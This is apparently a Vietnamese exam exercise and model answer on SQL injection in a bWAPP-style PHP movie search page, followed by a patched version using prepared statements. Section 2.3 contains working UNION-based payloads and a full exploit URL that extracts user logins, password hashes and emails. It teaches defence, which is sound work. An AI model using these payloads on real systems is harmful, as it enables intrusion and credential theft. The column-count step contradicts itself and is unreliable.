# TỐT NGHIỆP 2 - BÀI TẬP 05: KHAI THÁC LỖ HỔNG SQL INJECTION (SEARCH MOVIES - LIKE)

> **Dạng đề thi thực hành**: Phân tích mã nguồn, tìm lỗ hổng, xây dựng kịch bản khai thác và sửa lỗi an toàn.
> **Trọng số điểm thi**: ~2.7 - 3.0 điểm.
> **Nguồn bài tập**: `Tong_hop_bai_tap_tung_buoi_TN2.docx` (Bài tập 05).
> **Đối chiếu giảng viên**: Được chữa chi tiết trong video `Buổi chữa bài tập Tốt nghiệp 2 phần khai thác lỗ hổng`.

---

## 1. Đề bài và Mã nguồn gốc

Cho một trang web có mã nguồn như sau:

```php
<?php 
include("connect.php"); 
?> 
<!DOCTYPE html> 
<html> 
<head> 
</head> 
<body> 
<div id="main"> 
<form action="<?php echo($_SERVER["SCRIPT_NAME"]); ?>" method="GET"> 
<p> 
<label for="title">Search for a movie:</label> 
<input type="text" id="title" name="title" size="25"> 
<button type="submit" name="action" value="search">Search</button> 
</p> 
</form> 
<table id="table_yellow"> 
  <tr height="30" align="center"> 
    <td width="200"><b>Title</b></td> 
    <td width="80"><b>Release</b></td> 
    <td width="140"><b>Character</b></td> 
    <td width="80"><b>Genre</b></td> 
    <td width="80"><b>IMDb</b></td> 
   </tr> 
<?php 
if(isset($_GET["title"])) 
{ 
  $title = $_GET["title"]; 
  $sql = "SELECT * FROM movies WHERE title LIKE '%".$title."%'"; 
  $recordset = mysql_query($sql, $link); 
  if(!$recordset) 
  { 
?> 
    <tr height="50"> 
      <td colspan="5" width="580"><?php die("Error: " . mysql_error()); ?></td> 
    </tr> 
<?php 
  } 
  if(mysql_num_rows($recordset) != 0) 
  { 
    while($row = mysql_fetch_array($recordset))         
    { 
?> 
      <tr height="30"> 
        <td><?php echo $row["title"]; ?></td> 
        <td align="center"><?php echo $row["release_year"]; ?></td> 
        <td><?php echo $row["main_character"]; ?></td> 
        <td align="center"><?php echo $row["genre"]; ?></td> 
        <td align="center"><a href="http://www.imdb.com/title/<?php echo $row["imdb"]; ?>" target="_blank">Link</a></td> 
      </tr> 
<?php 
    } 
  }else 
  { 
?> 
    <tr height="30"> 
      <td colspan="5" width="580">No movies were found!</td> 
    </tr> 
<?php 
  } 
  mysql_close($link); 
} 
else 
{ 
?> 
  <tr height="30"> 
    <td colspan="5" width="580"></td> 
  </tr> 
<?php 
} 
?> 
</table> 
</div> 
</body> 
</html>
```

**Yêu cầu**:
1. Mô tả hoạt động của trang web.
2. Phân tích, tìm lỗ hổng an toàn trong mã nguồn.
3. Thực hiện kịch bản khai thác lỗ hổng an toàn đã tìm được.
4. Chỉnh sửa mã nguồn để đảm bảo an toàn cho chức năng này.

---

## 2. Lời giải chi tiết chuẩn bài thi tốt nghiệp

### 2.1. Mô tả hoạt động của trang web
- **Mục đích chức năng**: Tìm kiếm các bộ phim trong cơ sở dữ liệu dựa trên từ khóa do người dùng cung cấp.
- **Quy trình hoạt động**:
  1. *Giao diện người dùng*:
     - Một biểu mẫu HTML chứa ô nhập văn bản có tên `title` (`size="25"`), nhãn là "Search for a movie:".
     - Một nút submit có tên `action` với giá trị và nhãn là **"Search"**.
     - Phương thức gửi dữ liệu là `GET`, gửi tới chính script hiện tại (`$_SERVER["SCRIPT_NAME"]`).
     - Một bảng hiển thị kết quả `table_yellow` gồm 5 cột: Title, Release, Character, Genre, IMDb.
  2. *Quy trình xử lý ở máy chủ (PHP)*:
     - Nhận dữ liệu từ tham số `$_GET["title"]`.
     - Ghép chuỗi trực tiếp biến `$title` vào câu truy vấn SQL:
       `$sql = "SELECT * FROM movies WHERE title LIKE '%" . $title . "%'";`
     - Thực thi truy vấn bằng hàm `mysql_query()`.
     - Nếu truy vấn bị lỗi, dừng chương trình và in chi tiết lỗi hệ quản trị CSDL ra màn hình bằng hàm `mysql_error()`.
     - Nếu tìm thấy bản ghi (`mysql_num_rows($recordset) != 0`), lặp qua từng dòng và in dữ liệu vào bảng HTML: Title, Năm phát hành, Nhân vật, Thể loại và link IMDb.
     - Nếu không tìm thấy kết quả, in thông báo `"No movies were found!"`.
     - Đóng kết nối CSDL bằng `mysql_close()`.

---

### 2.2. Phân tích và tìm các lỗ hổng an toàn
Mã nguồn chứa **3 lỗ hổng bảo mật nghiêm trọng**:

1. **Lỗ hổng 1: SQL Injection trong mệnh đề LIKE (SQL Injection in LIKE Clause - CWE-89)**:
   - Dòng code gây lỗi:
     ```php
     $sql = "SELECT * FROM movies WHERE title LIKE '%".$title."%'";
     ```
   - Biến `$title` nhận trực tiếp từ tham số người dùng mà **không hề được kiểm tra, chuẩn hóa dữ liệu đầu vào** và **không sử dụng kỹ thuật liên kết tham số (Parameterized Queries)**.
   - Kẻ tấn công có thể chèn dấu nháy đơn `'` để đóng mệnh đề chuỗi `LIKE '%'`, sau đó chèn các mệnh đề SQL tùy ý như `OR 1=1` hoặc `UNION SELECT` để trích xuất toàn bộ cơ sở dữ liệu.

2. **Lỗ hổng 2: Lộ lọt thông tin nhạy cảm qua thông báo lỗi SQL (Information Exposure Through Error Message - CWE-209)**:
   - Dòng code:
     ```php
     die("Error: " . mysql_error());
     ```
   - In trực tiếp thông báo lỗi chi tiết của MySQL ra trình duyệt. Kẻ tấn công có thể lợi dụng để biết cấu trúc câu lệnh, phiên bản CSDL và thực hiện tấn công Error-based SQL Injection dễ dàng.

3. **Lỗ hổng 3: Thư viện `mysql_*` cổ điển đã bị loại bỏ (Deprecated & Insecure Library - CWE-477)**:
   - Thư viện `mysql_*` không hỗ trợ Prepared Statements một cách an toàn và đã bị loại bỏ hoàn toàn khỏi PHP 7.0+ trở lên.

---

### 2.3. Kịch bản khai thác lỗ hổng (Exploitation Scenario)

#### Bước 1: Thăm dò và xác nhận lỗ hổng (Probing)
- Nhập vào ô Search ký tự: `'`
- URL: `search.php?title=%27&action=search`
- Câu lệnh SQL trở thành:
  `SELECT * FROM movies WHERE title LIKE '%'%'`
- Kết quả: Máy chủ in thông báo lỗi:
  `Error: You have an error in your SQL syntax near '%'' at line 1`
  $\implies$ **Xác nhận ứng dụng bị dính lỗ hổng SQL Injection!**

---

#### Bước 2: Khai thác bỏ qua điều kiện tìm kiếm (Tải toàn bộ phim)
- **Payload**:
  ```sql
  test%' OR 1=1 -- 
  ```
- **Cơ chế**:
  Câu SQL trở thành:
  `SELECT * FROM movies WHERE title LIKE '%test%' OR 1=1 -- %'`
- Mệnh đề `1=1` luôn đúng, dấu gạch nối `-- ` biến phần còn lại thành chú thích.
- **Kết quả**: Toàn bộ kho phim trong cơ sở dữ liệu được hiển thị ra màn hình mà không cần biết tên phim.

---

#### Bước 3: Khai thác trích xuất dữ liệu người dùng (Union-based SQL Injection)
1. **Xác định số cột của câu truy vấn gốc**:
   - Sử dụng mệnh đề `ORDER BY`:
     - Nhập `test%' ORDER BY 5 -- ` $\to$ Thành công.
     - Nhập `test%' ORDER BY 8 -- ` $\to$ Thành công.
     - Thử bảng `movies` của bWAPP có **7 cột**: `id, title, release_year, genre, main_character, imdb, tickets_stock`.
     - Kiểm tra bằng `ORDER BY 7 -- ` $\to$ Thành công; `ORDER BY 8 -- ` $\to$ Báo lỗi `Unknown column '8'`.
     - $\implies$ **Câu truy vấn `SELECT *` trả về chính xác 7 cột!**

2. **Xác định vị trí các cột hiển thị trên bảng HTML**:
   - Payload:
     ```sql
     test%' UNION SELECT 1, 2, 3, 4, 5, 6, 7 -- 
     ```
   - Các số hiển thị tương ứng trên các cột:
     - Title: vị trí cột 2 (`title`)
     - Release: vị trí cột 3 (`release_year`)
     - Character: vị trí cột 5 (`main_character`)
     - Genre: vị trí cột 4 (`genre`)
     - IMDb: vị trí cột 6 (`imdb`)

3. **Trích xuất thông tin phiên bản cơ sở dữ liệu và người dùng hiện tại**:
   - Payload:
     ```sql
     test%' UNION SELECT 1, @@version, user(), database(), 5, 6, 7 -- 
     ```
   - Kết quả: Hiển thị phiên bản MySQL (ví dụ: `5.7.34-log`), tên user (`root@localhost`) và tên database (`bWAPP`).

4. **Trích xuất toàn bộ bảng tài khoản và mật khẩu của hệ thống (`users`)**:
   - Kẻ tấn công trích xuất trường `login` và `password` từ bảng `users`:
     ```sql
     test%' UNION SELECT 1, login, password, email, secret, 6, 7 FROM users -- 
     ```
   - **URL khai thác hoàn chỉnh**:
     ```
     http://target.com/search.php?title=test%25%27+UNION+SELECT+1%2C+login%2C+password%2C+email%2C+secret%2C+6%2C+7+FROM+users+--+&action=search
     ```
   - **Kết quả tàn khốc**: Toàn bộ bảng danh sách tài khoản, mật khẩu (mã băm SHA-1) và email của tất cả người dùng và quản trị viên hệ thống được hiển thị công khai ngay trên bảng kết quả phim!

---

### 2.4. Chỉnh sửa mã nguồn để đảm bảo an toàn

#### Biện pháp khắc phục chuẩn mực:
1. Nâng cấp lên **`mysqli` (hoặc `PDO`)**.
2. **Sử dụng Prepared Statements (Parameterized Queries)**:
   - Thay thế việc nối chuỗi bằng tham số vị trí `?`.
   - Khi tìm kiếm với `LIKE`, đưa ký tự `%` vào biến tham số trước khi truyền vào `bind_param()`:
     ```php
     $search_term = "%" . $title . "%";
     $stmt->bind_param("s", $search_term);
     ```
   - Cơ sở dữ liệu sẽ xử lý toàn bộ biến `$search_term` như một chuỗi dữ liệu thuần túy (Literal Value), không bao giờ biên dịch nó thành lệnh SQL, triệt tiêu $100\%$ lỗ hổng SQL Injection!
3. Loại bỏ hàm `die(mysql_error())`, thay bằng thông báo lỗi chung không tiết lộ thông tin kỹ thuật.
4. Áp dụng `htmlspecialchars()` khi in dữ liệu ra HTML để chống XSS.

#### Mã nguồn sau khi sửa đổi an toàn tuyệt đối:

```php
<?php 
// Khởi tạo kết nối MySQLi an toàn
$link = new mysqli("localhost", "db_user", "db_password", "bWAPP");
if ($link->connect_error) {
    die("Lỗi kết nối cơ sở dữ liệu!");
}
// Thiết lập charset UTF-8
$link->set_charset("utf8mb4");
?> 
<!DOCTYPE html> 
<html> 
<head> 
    <meta charset="UTF-8">
    <title>Search Movies - Safe</title>
</head> 
<body> 
<div id="main"> 
<form action="<?php echo htmlspecialchars($_SERVER["SCRIPT_NAME"], ENT_QUOTES, 'UTF-8'); ?>" method="GET"> 
<p> 
<label for="title">Search for a movie:</label> 
<input type="text" id="title" name="title" size="25" value="<?php echo isset($_GET['title']) ? htmlspecialchars($_GET['title'], ENT_QUOTES, 'UTF-8') : ''; ?>"> 
<button type="submit" name="action" value="search">Search</button> 
</p> 
</form> 
<table id="table_yellow" border="1" cellpadding="5"> 
  <tr height="30" align="center" bgcolor="#ffb717"> 
    <td width="200"><b>Title</b></td> 
    <td width="80"><b>Release</b></td> 
    <td width="140"><b>Character</b></td> 
    <td width="80"><b>Genre</b></td> 
    <td width="80"><b>IMDb</b></td> 
   </tr> 
<?php 
if(isset($_GET["title"]) && trim($_GET["title"]) !== "") 
{ 
    $title = trim($_GET["title"]); 
    
    // 1. Sử dụng Prepared Statement với tham số vị trí ?
    $sql = "SELECT title, release_year, main_character, genre, imdb FROM movies WHERE title LIKE ?"; 
    $stmt = $link->prepare($sql); 
    
    if(!$stmt) 
    { 
        // 2. Không in lỗi SQL ra màn hình
        echo "<tr height='50'><td colspan='5'>Có lỗi xảy ra khi xử lý yêu cầu!</td></tr>";
    } 
    else 
    {
        // 3. Chuẩn bị tham số LIKE an toàn và liên kết (bind_param)
        $search_param = "%" . $title . "%";
        $stmt->bind_param("s", $search_param);
        $stmt->execute();
        $recordset = $stmt->get_result();
        
        if($recordset->num_rows > 0) 
        { 
            while($row = $recordset->fetch_assoc())         
            { 
                // 4. Mã hóa đầu ra chống XSS
                $safe_title = htmlspecialchars($row["title"], ENT_QUOTES, 'UTF-8');
                $safe_release = htmlspecialchars($row["release_year"], ENT_QUOTES, 'UTF-8');
                $safe_character = htmlspecialchars($row["main_character"], ENT_QUOTES, 'UTF-8');
                $safe_genre = htmlspecialchars($row["genre"], ENT_QUOTES, 'UTF-8');
                $safe_imdb = htmlspecialchars($row["imdb"], ENT_QUOTES, 'UTF-8');
?> 
      <tr height="30"> 
        <td><?php echo $safe_title; ?></td> 
        <td align="center"><?php echo $safe_release; ?></td> 
        <td><?php echo $safe_character; ?></td> 
        <td align="center"><?php echo $safe_genre; ?></td> 
        <td align="center"><a href="http://www.imdb.com/title/<?php echo $safe_imdb; ?>" target="_blank">Link</a></td> 
      </tr> 
<?php 
            } 
        }
        else 
        { 
?> 
      <tr height="30"> 
        <td colspan="5" width="580" align="center">No movies were found!</td> 
      </tr> 
<?php 
        } 
        $stmt->close();
    }
    $link->close(); 
} 
else 
{ 
?> 
  <tr height="30"> 
    <td colspan="5" width="580" align="center">Vui lòng nhập tên phim để tìm kiếm.</td> 
  </tr> 
<?php 
} 
?> 
</table> 
</div> 
</body> 
</html>
```
